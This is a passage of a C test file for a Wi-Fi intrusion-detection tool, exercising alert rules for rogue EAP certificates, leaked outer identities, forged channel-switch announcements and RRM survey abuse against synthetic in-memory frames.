    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH), -1);

    db_close(); unlink(path);
}

static void test_eap_cert_cn_mismatch_quiet_without_baseline(void) {
    /* No baseline learned for the SSID: fail closed — "not checked",
     * never guessed as a mismatch. */
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe1,0x00,0x00,0x00,0x00,0x05};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x05};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert(bssid, sta, "evil.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    /* No ecn_write_baseline() call for "corp-wifi". */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH), -1);

    db_close(); unlink(path);
}

static void test_eap_cert_cn_mismatch_quiet_without_beacon(void) {
    /* The BSSID has never beaconed: no SSID to look a baseline up by. */
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe1,0x00,0x00,0x00,0x00,0x06};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x06};
    ecn_feed_cert(bssid, sta, "evil.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH), -1);

    db_close(); unlink(path);
}

static void test_eap_cert_cn_mismatch_quiet_without_db(void) {
    /* No open database at all: db_eap_baseline_read() itself refuses
     * (db_is_open() == 0), same fail-closed outcome. */
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    db_close();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe1,0x00,0x00,0x00,0x00,0x07};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x07};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert(bssid, sta, "evil.example");

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH), -1);
}

#endif /* WITH_SQLITE */

/* Runs in every config: with no session and no beacon, the rule must
 * not crash under WITH_SQLITE=0's no-op stub either. */
static void test_eap_cert_cn_mismatch_empty_state_is_quiet(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH), -1);
}

/* ── EAP_CERT_SELF_SIGNED (#273 week 4, second rule) ───────
 *
 * Reuses the CN_MISMATCH test harness above (ecn_tls_req,
 * ecn_tls_cert_record, ecn_build_cert, ecn_write_baseline, ecn_open_db)
 * — same raw-bytes convention, same real eap_track_observe() path. A
 * self-signed leaf is built by passing the same string as both
 * issuer_cn and subject_cn: ecn_build_name() emits identical DER bytes
 * for identical input, so x509_leaf.c's byte-for-byte issuer/subject
 * comparison (src/x509_leaf.c:343) reads it as self-signed, the same
 * way a real self-signed certificate's issuer and subject Name are the
 * same RDNSequence. */

#ifdef WITH_SQLITE

static void ecn_feed_cert_ss(const uint8_t bssid[6], const uint8_t sta[6],
                              const char *cn) {
    uint8_t cert[512];
    size_t clen = ecn_build_cert(cn, cn, cert);
    uint8_t rec[600];
    int rn = ecn_tls_cert_record(rec, cert, (int)clen);
    uint8_t f[700];
    int n = ecn_tls_req(f, EAP_TYPE_PEAP, rec, rn);
    eap_track_observe(bssid, sta, 1, f, n, time(NULL));
}

static void test_eap_cert_self_signed_fires_warn_uncorroborated(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe2,0x00,0x00,0x00,0x00,0x01};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x01};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert_ss(bssid, sta, "radius.corp.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "self-signed") != NULL);

    db_close(); unlink(path);
}

static void test_eap_cert_self_signed_crit_with_evil_twin(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe2,0x00,0x00,0x00,0x00,0x02};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x02};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert_ss(bssid, sta, "radius.corp.example");
    evil_twin_taint_mark_for_test(bssid);

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "EVIL_TWIN/KARMA_AP") != NULL);

    evil_twin_taint_clear();
    db_close(); unlink(path);
}

static void test_eap_cert_self_signed_crit_with_karma_ap(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe2,0x00,0x00,0x00,0x00,0x03};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x03};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert_ss(bssid, sta, "radius.corp.example");
    memcpy(s.karma_aps[0].bssid, bssid, 6);
    s.karma_count = 1;

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);

    db_close(); unlink(path);
}

static void test_eap_cert_self_signed_quiet_when_not_self_signed(void) {
    /* Issuer and subject CN differ: a normal CA-issued leaf, not
     * self-signed. ecn_feed_cert() (the CN_MISMATCH helper) always
     * builds issuer "Rogue CA" != subject, so this also proves the two
     * rules don't fire on each other's fixtures by accident. */
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe2,0x00,0x00,0x00,0x00,0x04};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x04};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert(bssid, sta, "radius.corp.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED), -1);

    db_close(); unlink(path);
}

static void test_eap_cert_self_signed_quiet_without_baseline(void) {
    /* No baseline learned for the SSID: fail closed, same reasoning as
     * CN_MISMATCH's own without-baseline test. */
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe2,0x00,0x00,0x00,0x00,0x05};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x05};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert_ss(bssid, sta, "radius.corp.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    /* No ecn_write_baseline() call for "corp-wifi". */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED), -1);

    db_close(); unlink(path);
}

static void test_eap_cert_self_signed_quiet_without_beacon(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe2,0x00,0x00,0x00,0x00,0x06};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x06};
    ecn_feed_cert_ss(bssid, sta, "radius.corp.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED), -1);

    db_close(); unlink(path);
}

static void test_eap_cert_self_signed_quiet_without_db(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    db_close();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe2,0x00,0x00,0x00,0x00,0x07};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x07};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert_ss(bssid, sta, "radius.corp.example");

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED), -1);
}

#endif /* WITH_SQLITE */

/* ── EAP_CERT_DEFAULT (#273 week 4, third rule) ────────────
 *
 * Baseline-free, unlike its two siblings above: no beacon, no
 * eap_baseline row and no open database are needed to fire, only a
 * decoded certificate whose Subject CN or Issuer CN matches
 * src/eap_cert_default.h's table. Reuses this file's DER/TLS
 * builders (ecn_tls_req, ecn_tls_cert_record, ecn_build_cert), with
 * one more wrapper that -- unlike ecn_feed_cert/ecn_feed_cert_ss --
 * sets issuer and subject independently, since a default-string match
 * on either field must be provable on its own.
 *
 * All of this section's non-trivial tests stay inside the
 * WITH_SQLITE guard below: not because the rule needs SQLite (it
 * does not — see its own header comment in
 * src/alerts/rules_eap_cert.c), but because the DER/TLS builders
 * these tests reuse (ecn_tls_req, ecn_tls_cert_record,
 * ecn_build_cert) are themselves declared inside the CN_MISMATCH
 * section's WITH_SQLITE guard above. Only the empty-state test below
 * needs no builder and runs in every config, same as its two
 * siblings'. */

#ifdef WITH_SQLITE

static void ecn_feed_cert_pair(const uint8_t bssid[6], const uint8_t sta[6],
                               const char *issuer_cn, const char *subject_cn) {
    uint8_t cert[512];
    size_t clen = ecn_build_cert(issuer_cn, subject_cn, cert);
    uint8_t rec[600];
    int rn = ecn_tls_cert_record(rec, cert, (int)clen);
    uint8_t f[700];
    int n = ecn_tls_req(f, EAP_TYPE_PEAP, rec, rn);
    eap_track_observe(bssid, sta, 1, f, n, time(NULL));
}

static void test_eap_cert_default_fires_on_subject_cn_match(void) {
    /* No beacon, no baseline, no open database: proves the rule needs
     * none of them. */
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe3,0x00,0x00,0x00,0x00,0x01};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x01};
    ecn_feed_cert_pair(bssid, sta, "Some Internal CA",
                       "Example Server Certificate");

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_DEFAULT);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "Example Server Certificate") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "Subject CN") != NULL);
}

static void test_eap_cert_default_fires_on_issuer_cn_match(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe3,0x00,0x00,0x00,0x00,0x02};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x02};
    ecn_feed_cert_pair(bssid, sta, "Example Certificate Authority",
                       "radius.corp.example");

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_DEFAULT);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "Example Certificate Authority") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "Issuer CN") != NULL);
}

static void test_eap_cert_default_quiet_when_neither_matches(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe3,0x00,0x00,0x00,0x00,0x03};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x03};
    ecn_feed_cert_pair(bssid, sta, "Rogue CA", "evil.example");

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_DEFAULT), -1);
}

static void test_eap_cert_default_fires_regardless_of_unrelated_baseline(void) {
    /* A beacon and a learned baseline for a *different* SSID/CN exist
     * -- proves the baseline is never consulted by this rule, unlike
     * its two siblings, which both read it. */
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe3,0x00,0x00,0x00,0x00,0x04};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x04};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert_pair(bssid, sta, "Some Internal CA",
                       "Example Server Certificate");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_DEFAULT);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "corp-wifi") != NULL);

    db_close(); unlink(path);
}
#endif /* WITH_SQLITE */

static void test_eap_cert_default_empty_state_is_quiet(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_DEFAULT), -1);
}

/* Runs in every config, same reasoning as CN_MISMATCH's own empty-state
 * test. */
static void test_eap_cert_self_signed_empty_state_is_quiet(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_CERT_SELF_SIGNED), -1);
}

/* ── EAP_OUTER_IDENTITY_LEAK (#273 week 4, fourth signal) ──
 *
 * The one rule in this file's table that is an exposure finding, not
 * an AiTM one -- it needs a plain EAP-Response/Identity frame, never
 * a TLS/certificate flight, so it gets its own tiny frame builder
 * rather than reusing ecn_tls_req/ecn_tls_cert_record above. Shares
 * ecn_open_db from the CN_MISMATCH section (still in scope: same
 * translation unit, declared above under the same WITH_SQLITE guard). */

#ifdef WITH_SQLITE

static int eoil_resp_id(uint8_t *f, const char *user) {
    int ul = (int)strlen(user);
    f[0] = 0x02; f[1] = 0x01; f[2] = 0x00; f[3] = (uint8_t)(5 + ul);
    f[4] = EAP_TYPE_IDENTITY;
    memcpy(f + 5, user, (size_t)ul);
    return 5 + ul;
}

static int eoil_write_baseline(const char *ssid, eap_identity_policy_t policy) {
    eap_baseline_t b; memset(&b, 0, sizeof(b));
    snprintf(b.ssid, sizeof(b.ssid), "%s", ssid);
    b.identity_policy = policy;
    char err[128];
    return db_eap_baseline_write(&b, err, sizeof(err));
}

static void test_eap_outer_identity_leak_fires_must_be_anonymous(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe4,0x00,0x00,0x00,0x00,0x01};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x01};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    uint8_t f[80];
    eap_track_observe(bssid, sta, 0, f, eoil_resp_id(f, "alice@corp.example"),
                      time(NULL));

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(eoil_write_baseline("corp-wifi", EAP_IDENTITY_MUST_BE_ANONYMOUS), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "alice@corp.example") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "corp-wifi") != NULL);

    db_close(); unlink(path);
}

static void test_eap_outer_identity_leak_quiet_when_anonymous(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe4,0x00,0x00,0x00,0x00,0x02};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x02};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    uint8_t f[80];
    eap_track_observe(bssid, sta, 0, f,
                      eoil_resp_id(f, "anonymous@corp.example"), time(NULL));

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(eoil_write_baseline("corp-wifi", EAP_IDENTITY_MUST_BE_ANONYMOUS), 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK), -1);

    db_close(); unlink(path);
}

static void test_eap_outer_identity_leak_realm_only_accepts_bare_realm(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe4,0x00,0x00,0x00,0x00,0x03};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x03};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    uint8_t f[80];
    eap_track_observe(bssid, sta, 0, f, eoil_resp_id(f, "@corp.example"),
                      time(NULL));

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(eoil_write_baseline("corp-wifi", EAP_IDENTITY_REALM_ONLY), 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK), -1);

    db_close(); unlink(path);
}

static void test_eap_outer_identity_leak_realm_only_fires_on_full_identity(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe4,0x00,0x00,0x00,0x00,0x04};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x04};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    uint8_t f[80];
    eap_track_observe(bssid, sta, 0, f, eoil_resp_id(f, "bob@corp.example"),
                      time(NULL));

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(eoil_write_baseline("corp-wifi", EAP_IDENTITY_REALM_ONLY), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "realm-only or anonymous") != NULL);

    db_close(); unlink(path);
}

static void test_eap_outer_identity_leak_free_never_fires(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe4,0x00,0x00,0x00,0x00,0x05};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x05};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    uint8_t f[80];
    eap_track_observe(bssid, sta, 0, f, eoil_resp_id(f, "carol@corp.example"),
                      time(NULL));

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(eoil_write_baseline("corp-wifi", EAP_IDENTITY_FREE), 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK), -1);

    db_close(); unlink(path);
}

static void test_eap_outer_identity_leak_quiet_without_baseline(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe4,0x00,0x00,0x00,0x00,0x06};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x06};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    uint8_t f[80];
    eap_track_observe(bssid, sta, 0, f, eoil_resp_id(f, "dave@corp.example"),
                      time(NULL));

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    /* No db_eap_baseline_write() call: nothing learned for this SSID.
     * Checked by mutation (converge.md step 5): removing the rule's own
     * `if (db_eap_baseline_read(...) != 1) continue;` left this
     * assertion green, because db_eap_baseline_read() memsets its out
     * parameter to all-zero before it looks for a row (src/db.c), and
     * zero is EAP_IDENTITY_FREE -- the one policy identity_violates_
     * policy() never fires for. So an unlearned SSID and a learned
     * FREE policy are indistinguishable to this rule by construction,
     * not only by this explicit gate; the case this test names is
     * real, but this mutation cannot isolate which of the two
     * mechanisms is holding it quiet. */

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK), -1);

    db_close(); unlink(path);
}

static void test_eap_outer_identity_leak_quiet_without_beacon(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe4,0x00,0x00,0x00,0x00,0x07};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x07};
    /* No add_beacon(): the session's BSSID has no known SSID to look a
     * baseline up by. Checked by mutation (converge.md step 5): forcing
     * the rule's own `if (!ssid || !ssid[0]) continue;` to never fire
     * left this assertion green, because db_eap_baseline_read() rejects
     * a NULL/empty SSID on its own (src/db.c, "empty SSID") before any
     * row lookup runs. The case this test names is real (no beacon, no
     * SSID) but this specific gate is not what isolates it -- the
     * baseline read's own defence does, the same redundancy its two
     * cert-rule siblings' "quiet_without_beacon" tests have. */
    uint8_t f[80];
    eap_track_observe(bssid, sta, 0, f, eoil_resp_id(f, "erin@corp.example"),
                      time(NULL));

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(eoil_write_baseline("corp-wifi", EAP_IDENTITY_MUST_BE_ANONYMOUS), 0);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK), -1);

    db_close(); unlink(path);
}
#endif /* WITH_SQLITE */

static void test_eap_outer_identity_leak_empty_state_is_quiet(void) {
    alerts_clear(); eap_track_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EAP_OUTER_IDENTITY_LEAK), -1);
}

/* ── CSA abuse rule (#63) ────────────────────────────────── */

static void add_csa(sloth_state_t *s, const uint8_t *bssid,
                    const uint8_t *ta, uint8_t chan, int source) {
    sloth_csa_event_t *e = &s->csa_events[s->csa_count++];
    memset(e, 0, sizeof(*e));
    memcpy(e->bssid, bssid, 6);
    memcpy(e->ta, ta ? ta : bssid, 6);
    e->new_channel = chan;
    e->switch_mode = 1;
    e->switch_count = 3;
    e->source = (uint8_t)source;
    e->ts = time(NULL);
}

static const uint8_t CSA_AP[6]    = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x70 };
static const uint8_t CSA_ROGUE[6] = { 0x66, 0x66, 0x66, 0x66, 0x66, 0x66 };

static void test_csa_legit_single_target_quiet(void) {
    /* One announcement, one destination, sent by the BSS itself. This
     * is DFS working, and it must stay silent. */
    alerts_clear(); ownership_clear(); csa_clear();
    sloth_state_t s; seed_state(&s);
    add_csa(&s, CSA_AP, CSA_AP, 36, CSA_SRC_BEACON);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_CSA_ABUSE), -1);
}

static void test_csa_forged_transmitter_is_crit(void) {
    alerts_clear(); ownership_clear(); csa_clear();
    sloth_state_t s; seed_state(&s);
    add_csa(&s, CSA_AP, CSA_ROGUE, 11, CSA_SRC_ACTION);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_CSA_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "forged TA") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "66:66:66:66:66:66") != NULL);
}

static void test_csa_beacon_address_mismatch_is_not_a_forgery(void) {
    /* A beacon's addr2 and addr3 are the same by construction, so a
     * mismatch there means the frame was misread rather than forged.
     * Treating it as a spoof would turn a parser bug into an attack. */
    alerts_clear(); ownership_clear(); csa_clear();
    sloth_state_t s; seed_state(&s);
    add_csa(&s, CSA_AP, CSA_ROGUE, 11, CSA_SRC_BEACON);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_CSA_ABUSE), -1);
}

static void test_csa_storm_fires(void) {
    alerts_clear(); ownership_clear(); csa_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < CSA_STORM_THRESH; i++)
        add_csa(&s, CSA_AP, CSA_AP, (uint8_t)(36 + i * 4), CSA_SRC_BEACON);
    /* The rule reads the live ring for the distinct count, so the ring
     * has to see the same events the snapshot does. */
    for (int i = 0; i < CSA_STORM_THRESH; i++)
        csa_observe(CSA_AP, CSA_AP, 36 + i * 4, 0, 1, 3,
                    CSA_SRC_BEACON, 6, time(NULL));
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_CSA_ABUSE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "storm") != NULL);
    csa_clear();
}

static void test_csa_repeat_of_one_target_is_not_a_storm(void) {
    /* An AP announcing the same switch on every beacon until it happens
     * is doing exactly what the standard says. Counting announcements
     * instead of destinations would fire on every DFS event. */
    alerts_clear(); ownership_clear(); csa_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < CSA_STORM_THRESH * 3; i++) {
        add_csa(&s, CSA_AP, CSA_AP, 36, CSA_SRC_BEACON);
        csa_observe(CSA_AP, CSA_AP, 36, 0, 1, 3, CSA_SRC_BEACON, 6,
                    time(NULL));
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_CSA_ABUSE), -1);
    csa_clear();
}

static void test_csa_target_hosting_a_twin_is_crit(void) {
    /* The destination is where a known rogue is sitting. That is the
     * difference between a channel change and a forced roam. */
    alerts_clear(); ownership_clear(); csa_clear();
    sloth_state_t s; seed_state(&s);
    add_csa(&s, CSA_AP, CSA_AP, 40, CSA_SRC_BEACON);
    beacon_ap_t *rogue = add_ap(&s, 0x71, "corp", "WPA2", RSN_AKM_PSK, 2, 120);
    rogue->channel = 40;
    twin_episode_t *t = &s.twin_episodes[s.twin_episode_count++];
    memset(t, 0, sizeof(*t));
    memcpy(t->twin_bssid, rogue->bssid, 6);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_CSA_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "known twin") != NULL);
}

static void test_csa_one_alert_per_bssid_not_per_event(void) {
    /* An AP announcing on every beacon must produce one finding, not
     * one per frame. */
    alerts_clear(); ownership_clear(); csa_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 5; i++)
        add_csa(&s, CSA_AP, CSA_ROGUE, 11, CSA_SRC_ACTION);
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_CSA_ABUSE), 1);
}


/* ── RRM survey abuse rule (#61) ─────────────────────────── */

static const uint8_t RRM_AP[6]  = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x80 };
static const uint8_t RRM_CLI[6] = { 0x12, 0x22, 0x33, 0x44, 0x55, 0x88 };

/* Drive the live RRM table — the rule reads it, not the snapshot. */
static void feed_rrm(const uint8_t *bssid, const uint8_t *sta,
                     int n, const char *ssid) {
    uint8_t f[160];
    memset(f, 0, 24);
    f[0] = 0xD0;
    memcpy(f + 4,  sta,   6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, bssid, 6);
    int off = 24;
    f[off++] = ACTION_CAT_RRM;
    f[off++] = RRM_ACT_MEASUREMENT_REQUEST;
    f[off++] = 0x01; f[off++] = 0x00; f[off++] = 0x00;
    int slen = ssid ? (int)strlen(ssid) : 0;
    f[off++] = 38;
    f[off++] = (uint8_t)(3 + 13 + (ssid ? 2 + slen : 0));
    f[off++] = 0x01; f[off++] = 0x00; f[off++] = RRM_MEAS_TYPE_BEACON;
    f[off++] = 81; f[off++] = 6;
    f[off++] = 0; f[off++] = 0; f[off++] = 0x64; f[off++] = 0; f[off++] = 0;
    for (int i = 0; i < 6; i++) f[off++] = 0xff;
    if (ssid) {
        f[off++] = 0; f[off++] = (uint8_t)slen;
        memcpy(f + off, ssid, (size_t)slen); off += slen;
    }
    for (int i = 0; i < n; i++) rrm_parse_action(f, off, time(NULL));
}

static void test_rrm_asking_about_its_own_ssid_is_quiet(void) {
    /* A controller steering its own clients asks about networks it
     * advertises. This is 802.11k working, at any rate. */
    alerts_clear(); ownership_clear(); rrm_clear();
    sloth_state_t s; seed_state(&s);
    beacon_ap_t *a = add_ap(&s, 0x80, "corp-wifi", "WPA2", RSN_AKM_PSK, 2, 300);
    (void)a;
    feed_rrm(RRM_AP, RRM_CLI, RRM_SURVEY_THRESH * 2, "corp-wifi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RRM_SURVEY_ABUSE), -1);
    rrm_clear();
}

static void test_rrm_fishing_for_a_foreign_ssid_fires(void) {
